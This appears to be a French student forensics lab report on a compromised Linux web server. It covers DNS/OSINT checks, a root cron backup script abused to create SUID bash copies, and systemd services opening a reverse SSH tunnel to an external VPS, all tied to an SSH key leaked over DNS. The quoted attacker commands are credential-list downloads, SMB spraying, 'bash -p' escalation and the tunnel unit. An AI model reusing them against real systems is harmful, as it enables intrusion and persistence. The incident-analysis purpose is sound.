# Lab 02 — OSINT et analyse forensique d'une image disque Linux

**Projet :** Digital Forensics Lab — Dino-Secure  
**Support analysé :** `webserver_disk.raw`  
**Corrélation :** Lab 01 — `merged.pcap` (transfert DNS d'une clé SSH)  

## 1. Contexte et objectifs

À la suite de l'analyse du trafic réseau, Dino-Secure suspecte une compromission d'un serveur Linux. Selon le scénario, une LAN party a été organisée sur l'infrastructure de l'entreprise avant l'apparition d'activités inhabituelles.

**Hypothèse centrale de l'enquête :** la paire de clés SSH dont le contenu a été retrouvé dans le trafic DNS du Lab 01 pourrait avoir permis un accès SSH ultérieur au compte `webadmin`. Le Lab 02 confirme une authentification réussie avec **la même empreinte cryptographique**, puis des actions compatibles avec une élévation de privilèges durant la session.

Les objectifs de cette manipulation sont :

- Étudier la présence publique de Dino-Secure sur Internet.
- Analyser l'image disque du serveur suspect à l'aide d'Autopsy.
- Identifier les actions suspectes, les éventuelles élévations de privilèges et les mécanismes de persistance.
- Reconstituer la chronologie des événements.
- Corréler les artefacts disque avec les preuves réseau du Lab 01 pour évaluer un éventuel accès SSH au moyen d'une clé compromise.

## 2. Méthodologie

L'image `webserver_disk.raw` a été ouverte dans Autopsy, en lecture seule. L'analyse s'est concentrée sur le volume Linux, notamment les répertoires `/home`, `/etc`, `/opt`, `/var/log`, `/var/spool/cron` et `/var/www/html`.

Certains journaux et fichiers ont été exportés pour une analyse complémentaire sur Kali Linux.

La méthodologie repose sur le recoupement des historiques Bash, des métadonnées des fichiers, des configurations Cron et systemd ainsi que des journaux SSH et Apache.

Les résultats du Lab 01 (`merged.pcap`) ont été rapprochés des clés présentes dans `authorized_keys` et de la trace d'authentification `sshd-session`. Les empreintes de clés publiques SSH sont utilisées pour établir la correspondance.


## 3. OSINT — Infrastructure publique

### 3.1 Analyse DNS

Commandes exécutées :

```bash
dig dino-secure.be A +noall +answer
dig dino-secure.be MX +noall +answer
dig dino-secure.be NS +noall +answer
dig dino-secure.be TXT +noall +answer
```

| Type | Valeur observée |
|---|---|
| A | `51.91.236.255` |
| MX | `mx1.mail.ovh.net` (1), `mx2.mail.ovh.net` (5), `mx3.mail.ovh.net` (100) |
| NS | `ns107.ovh.net`, `dns107.ovh.net` |
| TXT | `v=spf1 include:mx.ovh.com ~all` |

Ces résultats montrent que Dino-Secure utilise les services OVH pour son DNS et sa messagerie.

Le mécanisme SPF est présent. La terminaison `~all` correspond à un *SoftFail* pour les serveurs non couverts par la politique.

### 3.2 Politique DMARC

```bash
dig _dmarc.dino-secure.be TXT +noall +answer
```

Résultat :

```text
v=DMARC1; p=none; aspf=r
```

Le domaine dispose d'une politique DMARC en mode observation (`p=none`), avec un alignement SPF souple (`aspf=r`).

Cette configuration ne demande pas le rejet des courriels échouant à DMARC. Elle représente un niveau de protection relativement faible contre l'usurpation d'identité par courriel.


### 3.3 Contenu public

Un article intitulé **« DinoSecure CyberSync (Twitch Event) »** a été identifié sur le site public :

https://dino-secure.be/?p=121

L'article mentionne la plateforme DinoForge CyberSync, liée à l'organisation d'un événement et à des ressources multimédias.

Cette information fournit un contexte intéressant à la LAN party évoquée dans l'énoncé. Aucun lien direct avec la compromission n'a cependant été démontré.

### 3.5 Identification d'un VPS externe

L'adresse `91.134.142.27`, retrouvée dans les artefacts du disque, a fait l'objet de vérifications DNS et WHOIS.

```bash
dig -x 91.134.142.27 +noall +answer
dig vps-f2e36ff8.vps.ovh.net A +short
whois 91.134.142.27
dig -x 51.91.236.255 +short
```

| Élément | Résultat |
|---|---|
| Adresse externe | `91.134.142.27` |
| PTR | `vps-f2e36ff8.vps.ovh.net` |
| Fournisseur | OVH SAS |
| ASN | `AS16276` |
| Réseau | `91.134.0.0/16` |
| Pays WHOIS | France |
| IP du site | `51.91.236.255` |
| PTR du site | `cluster129.hosting.ovh.net` |

Le serveur externe possède un nom DNS caractéristique d'un VPS OVH. Le domaine principal pointe vers une autre adresse, dont le PTR est cohérent avec un hébergement web OVH.

Ces informations ne permettent pas d'identifier le propriétaire du VPS.

## 4. Analyse du système Linux

### 4.1 Comptes utilisateurs

L'examen de `/etc/passwd` identifie notamment l'utilisateur `webadmin`, UID 1000, disposant d'un répertoire personnel et du shell Bash.

Le dossier `/home/webadmin` contient plusieurs éléments intéressants :

- `.bash_history`
- `.ssh/`
- `linpeas.sh`

### 4.2 Historique Bash

L'analyse de `.bash_history` révèle différentes activités suspectes.

**Activités liées à la LAN party**

L'historique contient des commandes de téléchargement et de lancement du jeu Jump'n'Bump, ainsi que la création d'un dossier `lan`.

**Reconnaissance réseau**

```bash
nmap 10.10.10.0/24
```

Cette commande correspond à une reconnaissance du réseau interne.

**Téléchargement de listes d'identifiants**

```bash
wget 91.134.142.27:8888/users.txt
wget 91.134.142.27:8888/passwords.txt
```

Ces commandes tentent de récupérer des listes de noms d'utilisateurs et de mots de passe depuis le serveur externe.

**Utilisation de NetExec**

```bash
nxc smb 10.10.10.1 -u users.txt -p passwords.txt
```

Cette commande suggère une tentative de test d'identifiants sur SMB. L'historique ne permet pas de conclure à une authentification réussie.

**Recherche d'élévation de privilèges**

Le fichier contient également des traces de téléchargement et d'utilisation de `linpeas.sh`.

Enfin, plusieurs commandes montrent des modifications de scripts de sauvegarde, la création de copies de Bash et l'utilisation de l'option `-p`.

Ces éléments ont motivé une investigation approfondie du répertoire `/opt/backup`.

## 5. Élévation de privilèges

### 5.1 Analyse de `backup.sh`

Le fichier `/opt/backup/backup.sh` appartient à `root`, mais possède les permissions `0777`.

Tous les utilisateurs peuvent donc le modifier.

Contenu examiné :

```bash
#!/bin/bash
# Nightly backup script for web content
# Created by intern
# Last update 07/11/2026
# NOTE: chmod 777'd by intern to fix "permission denied" error -> fix later!!!

tar -czf /opt/backup/sentinel.tar.gz /var/www/html 2>/dev/null

cp /bin/bash /tmp/yolo; chmod u+s /tmp/yolo
cp /bin/bash /opt/backup/yolo; chmod u+s /opt/backup/yolo
```

Les dernières commandes créent des copies de Bash et activent leur bit SUID.

Puisque ce script est exécuté sous `root`, ces copies peuvent appartenir à `root` et conserver des permissions permettant une élévation de privilèges.


### 5.2 Exécution automatique avec Cron

La crontab de `root`, située dans `/var/spool/cron/crontabs/root`, contient :

```cron
*/2 * * * * /opt/backup/backup.sh
```

Le script est exécuté toutes les deux minutes.

Les journaux confirment deux exécutions particulièrement importantes :

```text
2026-11-12T14:10:01-05:00 CRON[61693]:
(root) CMD (/opt/backup/backup.sh)

2026-11-12T14:12:01-05:00 CRON[61707]:
(root) CMD (/opt/backup/backup.sh)
```

En heure belge, ces événements correspondent à **20:10:01 et 20:12:01**, le 12 novembre 2026.

Les métadonnées montrent que :

- `backup.sh` a été modifié à **20:10:29**.
- `/opt/backup/yolo` a été créé à **20:12:01**.

La modification du script intervient donc entre les deux exécutions de Cron. La création du fichier SUID coïncide avec la seconde.

Cette corrélation renforce fortement la reconstruction de l'élévation de privilèges.

### 5.3 Analyse du fichier `yolo`

L'examen de `/opt/backup/yolo` révèle :

| Propriété | Valeur |
|---|---|
| Propriétaire | `root` |
| UID | `0` |
| Permissions | `4755` |
| Taille | `1 298 416` octets |
| Création | 12/11/2026 à 20:12:01 CET |
| Dernière modification relevée | 17/11/2026 à 15:18:01 CET |

Le bit SUID est activé.

Pour vérifier l'origine du fichier, les copies exportées de `yolo` et de Bash ont été comparées.

```bash
sha256sum yolo bash
```

Résultat :

```text
223fe8564b60636bc738b6178d3ba9a50ef7d791266b0efae6363bb716e4c47f  yolo
223fe8564b60636bc738b6178d3ba9a50ef7d791266b0efae6363bb716e4c47f  bash
```

Les empreintes SHA-256 sont identiques.

Cela confirme que `yolo` possède le même contenu binaire que Bash.

L'historique contient notamment :

```bash
/tmp/yolo -p
/opt/backup/yolo -p
```

Ces commandes indiquent une tentative d'utilisation des copies SUID pour conserver les privilèges.

**Conclusion :** la mise en place d'une copie SUID de Bash est démontrée. En revanche, nous ne disposons pas d'une sortie de commande enregistrant directement l'obtention effective d'un shell `root`.


## 6. Persistance par systemd et SSH

### 6.1 Service `citron.service`

Un fichier suspect a été identifié :

```text
/etc/systemd/system/citron.service
```

Sa configuration contient :

```ini
[Unit]
Description=Citron
Wants=network-online.target
After=network-online.target

[Service]
Type=simple
User=webadmin
ExecStart=/usr/bin/ssh -i /home/webadmin/.ssh/tartecitron -N -R 2222:localhost:22 -o ExitOnForwardFailure=yes -o ServerAliveInterval=30 -o ServerAliveCountMax=3 -o StrictHostKeyChecking=yes sysadmin@91.134.142.27
Restart=always
RestartSec=10

[Install]
WantedBy=multi-user.target
```

Ce service configure un **tunnel SSH inversé** vers `91.134.142.27`.

L'option `-R 2222:localhost:22` demande une redirection du port distant `2222` vers le serveur SSH local.

La présence d'un lien dans `multi-user.target.wants` indique que le service est activé pour le démarrage.

La configuration utilise une clé SSH privée nommée `tartecitron`, retrouvée dans le répertoire `.ssh` de `webadmin`.

Les journaux montrent plusieurs tentatives de lancement, avec notamment des erreurs `255/EXCEPTION`.

Un dernier démarrage a été observé sans échec immédiatement consigné dans le journal étudié.

**Cela ne suffit pas à démontrer que le tunnel SSH inversé a fonctionné.**

### 6.2 Service `citronmelon.service`

Un deuxième service suspect a été découvert :

```text
/etc/systemd/system/citronmelon.service
```

Il contient notamment :

```ini
[Service]
Type=simple
User=forensiclab
ExecStart=/usr/bin/ssh -N -o BatchMode=yes -o ServerAliveInterval=30 -o ServerAliveCountMax=3 -p 22 hacker@91.134.142.27
Restart=on-failure
RestartSec=30
```

Le service tente d'exécuter SSH sous l'identité `forensiclab`.

Or, cet utilisateur n'a pas été retrouvé dans `/etc/passwd`.

Les journaux analysés présentent **3 007 tentatives de lancement échouées** avec :

```text
status=217/USER
```

La première tentative observée date du 16 novembre à 14:02:47 CET. La dernière erreur observée date du 17 novembre à 15:18:18 CET.

Ces résultats indiquent que les tentatives échouent à l'étape de résolution de l'utilisateur, avant l'exécution effective du programme SSH.

Contrairement à `citron.service`, la commande de `citronmelon.service` ne contient pas l'option `-R`.


### 6.3 Artefacts SSH

L'analyse de `/home/webadmin/.ssh/` a révélé plusieurs éléments :

- `authorized_keys`
- `known_hosts`
- La clé privée `tartecitron`
- La clé publique correspondante

Le fichier `known_hosts` contient des entrées associées à `91.134.142.27`.

Ces éléments montrent une configuration SSH impliquant ce serveur externe. Ils ne suffisent pas à prouver que le tunnel SSH inversé a fonctionné.

### 6.4 Corrélation avec le Lab 01 — Clé privée SSH reconstituée dans le trafic DNS

Cette découverte constitue un **lien technique majeur entre les deux laboratoires**.

Dans le [Lab 01 — Analyse réseau](01-network-forensics.md), des requêtes DNS émises par `10.1.73.78` vers des résolveurs contenaient des fragments de fichiers encodés dans les noms interrogés, sous le domaine `ilovekan.guru`. Leur reconstruction a permis de retrouver :

- `/home/webadmin/.ssh/authorized_keys` : une clé publique SSH Ed25519 ;
- `/home/webadmin/.ssh/id_ed25519` : une **clé privée SSH Ed25519 valide**, associée à cette clé publique.

La clé publique dérivée de la clé privée reconstruite possède l'empreinte :

```text
SHA256:G8a+O7yJO+qu4yQZkSac9m6zwtIacDMlhatI6+mZWwQ
```

Sur l'image disque du **Lab 02**, le fichier `/home/webadmin/.ssh/authorized_keys` contient une clé publique avec **cette même empreinte**. Les données retrouvées dans le PCAP correspondent donc bien à une clé autorisée sur le serveur examiné.

Le journal SSH fournit une troisième concordance :

```text
2026-11-12T13:56:37-05:00 sshd-session[2569]: Accepted publickey for webadmin from 10.121.3.3 port 55107 ssh2: ED25519 SHA256:G8a+O7yJO+qu4yQZkSac9m6zwtIacDMlhatI6+mZWwQ
```

Cette authentification est **réussie** et a eu lieu le **12 novembre 2026 à 19:56:37 CET**. Elle nécessite l'utilisation d'une clé privée correspondant à la clé publique autorisée ; les journaux ne disent toutefois pas **qui** détenait la clé privée ni **comment** cette personne l'avait obtenue.

| Source | Preuve observée | Ce qu'elle établit |
|---|---|---|
| Lab 01 — `merged.pcap` | Contenu des clés privée et publique transporté dans les noms DNS | Exposition de matériel d'authentification dans le trafic capturé |
| Lab 02 — `authorized_keys` | Empreinte de clé publique identique | La clé exposée correspond à une clé autorisée pour `webadmin` |
| Lab 02 — journal SSH | `Accepted publickey` avec la même empreinte | Authentification SSH effective à l'aide de la paire correspondante |

**Conclusion de corrélation :** le lien entre fuite de matériel d'authentification et accès SSH ultérieur est **techniquement compatible et fortement étayé**. Il n'est pas prouvé que le client `10.121.3.3` ait obtenu sa clé à partir du trafic DNS, ni que l'authentification soit malveillante. La réception des requêtes par l'infrastructure d'un attaquant n'est pas établie par le PCAP.

**Ne pas confondre les clés :** `id_ed25519` est la clé reconstituée à partir des requêtes DNS ; `tartecitron` est une autre clé SSH référencée dans `citron.service`. Aucune identité entre elles n'a été démontrée.



## 7. Analyse des journaux d'authentification

Plusieurs connexions SSH entrantes ont été identifiées dans les journaux.

| Date et heure CET | Adresse source | Authentification |
|---|---|---|
| 12/11/2026 15:18:19 | `10.121.3.5` | Mot de passe accepté pour `webadmin` |
| 12/11/2026 19:56:37 | `10.121.3.3` | Clé publique acceptée pour `webadmin`, empreinte `G8a+O7y...` identique à celle du Lab 01 |
| 12/11/2026 20:31:18 | `10.121.3.3` | Mot de passe accepté pour `webadmin` |

La session ouverte à 19:56:37 s'est terminée à 20:39:08.

Elle était donc active pendant la modification de `backup.sh` et la création de `yolo`.

La session SSH ouverte à 19:56 utilise **exactement la clé publique correspondant au matériel SSH exposé dans le Lab 01**. Elle précède la modification de `backup.sh` (20:10:29) et la création de `yolo` (20:12:01). Cette séquence fait de l'accès SSH par clé compromise **une hypothèse prioritaire pour l'accès ayant permis les actions observées**.

D'autres connexions locales depuis `::1` ont également été observées le 16 novembre.

Leur relation exacte avec les tentatives de tunnel SSH reste indéterminée.

## 8. Autres vérifications

### 8.1 Historique de root

Le fichier `/root/.bash_history` contient différentes commandes d'administration ainsi que des commandes d'édition de l'historique.

Une modification intentionnelle des traces est envisageable, mais nous ne disposons pas de suffisamment d'éléments pour l'établir.

### 8.2 Fichier `/tmp/yolo`

L'historique mentionne :

```bash
/tmp/yolo -p
```

Cependant, le fichier n'a pas été retrouvé lors de l'examen du répertoire `/tmp`.

La consultation des fichiers supprimés dans Autopsy n'a pas permis de le récupérer.

Son absence ne prouve pas qu'il n'a jamais existé.

### 8.3 Vérification des fichiers du serveur web

Le répertoire `/var/www/html` contient les fichiers `index.html`, `app.js` et `styles.css`.

L'application correspond à une interface intitulée **Sentinel Security Operations**, qui précise utiliser des données de démonstration et ne pas être connectée à une plateforme de sécurité réelle.

Les incidents affichés dans `app.js` ne peuvent donc pas être considérés comme de véritables alertes concernant Dino-Secure.

L'analyse des fichiers web et des journaux Apache disponibles n'a révélé aucun point d'entrée évident.

## 9. Chronologie consolidée

**Toutes les heures sont exprimées en CET.**

| Date et heure | Événement |
|---|---|
| 10/11/2026 vers 15:42 | Modification des fichiers du site de démonstration |
| 11/11/2026 23:42:15 | Première série observée de requêtes DNS avec données encodées (Lab 01, heure convertie depuis UTC) |
| 12/11/2026 15:18:19 | Connexion SSH par mot de passe depuis `10.121.3.5` |
| 12/11/2026 15:39:02–15:39:31 | Dernière série DNS analysée (Lab 01) ; reconstruction d'une clé privée SSH valide |
| 12/11/2026 19:56:37 | Connexion SSH acceptée depuis `10.121.3.3` avec la même empreinte de clé que dans le Lab 01 |
| 12/11/2026 20:10:01 | Exécution de `backup.sh` par Cron sous `root` |
| 12/11/2026 20:10:29 | Modification enregistrée de `backup.sh` |
| 12/11/2026 20:12:01 | Nouvelle exécution de Cron et création de `yolo` |
| 12/11/2026 20:31:18 | Nouvelle connexion SSH depuis `10.121.3.3` |
| 12/11/2026 20:39:08 | Fermeture de la session SSH initiale |
| 16/11/2026 14:02:47 | Début des échecs observés de `citronmelon.service` |
| 16/11/2026 vers 14:17–14:30 | Tentatives de démarrage de `citron.service` |
| 17/11/2026 15:18:18 | Dernier échec observé de `citronmelon.service` |

## 10. Indicateurs de compromission et artefacts

| Type | Indicateur | Rôle observé |
|---|---|---|
| IP externe | `91.134.142.27` | Source de téléchargements et destination SSH configurée |
| Domaine DNS suspect (Lab 01) | `ilovekan.guru` | Noms DNS porteurs de fragments encodés |
| IP source des requêtes DNS (Lab 01) | `10.1.73.78` | Origine du trafic DNS contenant les fragments de clés |
| IP source SSH | `10.121.3.3` | Connexion par clé acceptée le 12/11 à 19:56:37 CET |
| Domaine | `vps-f2e36ff8.vps.ovh.net` | DNS inverse du serveur externe |
| Port | `8888/TCP` | Téléchargements de listes d'identifiants |
| Port | `2222/TCP` | Port demandé pour le tunnel inversé |
| Réseau | `10.10.10.0/24` | Cible de reconnaissance |
| Hôte | `10.10.10.1` | Cible de la commande NetExec |
| Fichier | `/opt/backup/backup.sh` | Script vulnérable exécuté sous root |
| Fichier | `/opt/backup/yolo` | Copie SUID de Bash |
| Service | `citron.service` | Tunnel SSH inversé configuré |
| Service | `citronmelon.service` | Service suspect échouant |
| Fichier | `/home/webadmin/.ssh/tartecitron` | Clé SSH privée associée à la persistance |
| Fichiers | `/home/webadmin/.ssh/authorized_keys` et `id_ed25519` (Lab 01) | Clé publique sur disque et clé privée reconstruite dans le PCAP |
| Empreinte SSH | `SHA256:G8a+O7yJO+qu4yQZkSac9m6zwtIacDMlhatI6+mZWwQ` | Correspondance cryptographique DNS ↔ disque ↔ authentification |
| Fichier | `/home/webadmin/.bash_history` | Traces des commandes suspectes |

## 11. Constats

### Éléments confirmés

- `backup.sh` appartenait à `root` et possédait les permissions `0777`.
- Le script était exécuté automatiquement par Cron sous `root`.
- Il contenait des commandes créant des copies SUID de Bash.
- `/opt/backup/yolo` possédait le bit SUID et appartenait à `root`.
- `yolo` et Bash avaient une empreinte SHA-256 identique.
- L'historique de `webadmin` contenait des commandes de reconnaissance et d'utilisation des copies SUID.
- `citron.service` configurait un tunnel SSH inversé vers `91.134.142.27`.
- `citronmelon.service` échouait de manière répétée avec le statut `217/USER`.
- L'adresse externe était associée à l'infrastructure OVH lors de l'enquête OSINT.
- Le Lab 01 a permis de reconstruire une clé privée SSH valide à partir des fragments de données transportés dans les requêtes DNS.
- Sa clé publique correspond à celle autorisée pour `webadmin` sur le disque du Lab 02.
- Le 12 novembre à 19:56:37 CET, une authentification SSH a été **acceptée** pour `webadmin` avec la même empreinte de clé. La session était active pendant les modifications conduisant à la création de `yolo`.


## 12. Hypothèse de chaîne d'attaque et évaluation du point d'entrée

Les éléments recueillis permettent de proposer **un scénario cohérent**, sans présenter ses étapes incertaines comme démontrées :

1. **Compromission préalable — origine inconnue.** Un accès ou un processus sur la machine permet de lire du matériel SSH et d'émettre les requêtes DNS observées dans le Lab 01. Le premier accès ayant rendu cela possible n'a pas été identifié.
2. **Exposition de la clé SSH — constat confirmé.** Le trafic DNS de `merged.pcap` contient des fragments reconstruisant une clé privée Ed25519 valide correspondant à `authorized_keys` de `webadmin`.
3. **Réutilisation possible de la clé — hypothèse forte, non attribuée.** À 19:56:37 CET, une connexion SSH depuis `10.121.3.3` est acceptée avec cette même paire de clés. L'authentification est confirmée, mais son caractère malveillant et l'origine de la clé détenue par le client restent inconnus.
4. **Élévation de privilèges — mécanisme confirmé.** Pendant cette session, le script root `backup.sh` est modifié ; Cron le lance à 20:12:01 et une copie de Bash appartenant à `root` avec le bit SUID est créée.
5. **Persistance — configuration confirmée.** Des services systemd sont mis en place pour tenter des connexions SSH vers le VPS `91.134.142.27`. La réussite du tunnel `citron.service` n'est pas démontrée.

**Appréciation :** la clé SSH exposée dans le Lab 01 est **une piste prioritaire pour expliquer une entrée ou une reprise d'accès au compte `webadmin`**, et un vecteur plausible vers les actions de privilèges observées.

## 13. Conclusion

L'analyse forensique de l'image disque Linux de Dino-Secure a permis d'identifier une chaîne d'élévation de privilèges fortement corroborée.

Le script de sauvegarde `backup.sh`, exécuté automatiquement par Cron avec les privilèges de `root`, possédait des permissions excessives permettant sa modification. Des commandes suspectes y ont été ajoutées afin de créer une copie SUID de Bash.

Les métadonnées, les journaux Cron et les empreintes SHA-256 de `yolo` confirment les éléments essentiels de ce mécanisme.

L'investigation a également révélé une tentative de mise en place de persistance par SSH inversé via `citron.service`, en direction de `91.134.142.27`, une adresse associée à un VPS probable de l'infrastructure OVH.

**Le recoupement le plus important relie désormais les Labs 01 et 02 :** la clé privée SSH potentiellement exfiltrée via les requêtes DNS correspond à la clé publique autorisée sur le serveur, et une session SSH a été acceptée avec cette même clé avant la création de la copie SUID. Cette séquence fait de **l'accès SSH au moyen d'une clé compromise un scénario plausible et prioritaire**
Les recherches OSINT ont permis de mieux comprendre l'environnement public de Dino-Secure et de contextualiser le serveur externe retrouvé dans les artefacts.

---
